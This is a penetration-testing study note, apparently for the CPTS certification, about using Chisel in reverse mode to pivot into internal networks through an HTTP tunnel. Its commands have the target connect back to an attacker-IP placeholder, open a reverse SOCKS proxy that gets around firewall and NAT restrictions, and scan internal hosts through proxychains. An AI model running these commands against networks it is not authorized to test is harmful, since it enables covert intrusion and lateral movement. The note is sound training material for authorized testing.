---
module: Pivoting And Tunneling
category: tool
os: [linux]
tags:
  - cpts
  - pivoting
  - tunneling
  - chisel
  - socks5
  - proxy
---

# Chisel

**Chisel** is a Go-based tunneling tool that transports TCP traffic over **HTTP/HTTPS**. It is commonly used during penetration tests to:

- Pivot into internal networks
- Bypass firewall and NAT restrictions
- Expose internal services
- Create SOCKS5 proxies for tools like `proxychains`, `nmap`, and `Metasploit`

Unlike traditional SSH tunneling, Chisel can operate in environments where SSH access is unavailable, provided outbound HTTP/HTTPS connectivity to the Chisel server is allowed.

---

## Reverse Mode (`--reverse`)

In reverse mode:

- **Attacker:** Runs the Chisel **server**
- **Target:** Runs the Chisel **client** and initiates the connection

This is useful when the target cannot accept inbound connections but can make outbound HTTP/HTTPS connections.

Using `R:socks`, the client requests the server to expose a SOCKS5 proxy on the attacker's machine (default: `127.0.0.1:1080`).

---

## Commands

### Attacker

Start the Chisel server in reverse mode:

```bash
./chisel server -p 8080 --reverse
```

### Target

Connect back to the attacker and request a reverse SOCKS proxy:

```bash
./chisel client <ATTACKER_IP>:8080 R:socks
```

---

## Process Architecture

```mermaid
graph TD

    subgraph Attacker
        Tools[Proxychains / Nmap / Metasploit]
        Socks[SOCKS5 Proxy<br>127.0.0.1:1080]
        Server[Chisel Server<br>Port 8080]

        Tools --> Socks
        Socks --> Server
    end

    Server <-->|HTTP/HTTPS Tunnel| Client[Chisel Client]

    subgraph Target
        Client --> Internal[Internal Network]
    end
```

---

## Traffic Flow

```mermaid
sequenceDiagram
    autonumber
    participant A as Attacker (Chisel Server)
    participant T as Target (Chisel Client)
    participant I as Internal Network

    T->>A: Establishes outbound HTTP/HTTPS tunnel
    A->>T: Forwards SOCKS traffic
    T->>I: Connects to internal host
    I-->>T: Response
    T-->>A: Returns response through tunnel
```

---

## Verification

Confirm the SOCKS listener is bound on the attacker machine:

```bash
ss -lntp | grep 1080
```

Test connectivity through the tunnel with `proxychains`:

```bash
proxychains nmap -sT -Pn -n <INTERNAL_TARGET_IP>
```

---

## Cleanup

Stop the Chisel client and server with `Ctrl+C` when finished.

---

## Key Points

- `--reverse` allows the **target** to initiate the tunnel.
- `R:socks` creates a SOCKS5 listener on the **attacker (server)**.
- Offensive tools communicate only with the local SOCKS proxy; Chisel transparently forwards the traffic through the HTTP/HTTPS tunnel.
- You may also port forward using Chisel.

## See Also

- [[Ligolo-ng]] — Layer 3 pivoting over a [[TUN Interfaces|TUN interface]] (no SOCKS/proxychains required).
- [[Ligolo-ng + Metasploit Internal Pivot Guide]] — Example workflow combining Ligolo-ng pivoting and Metasploit.
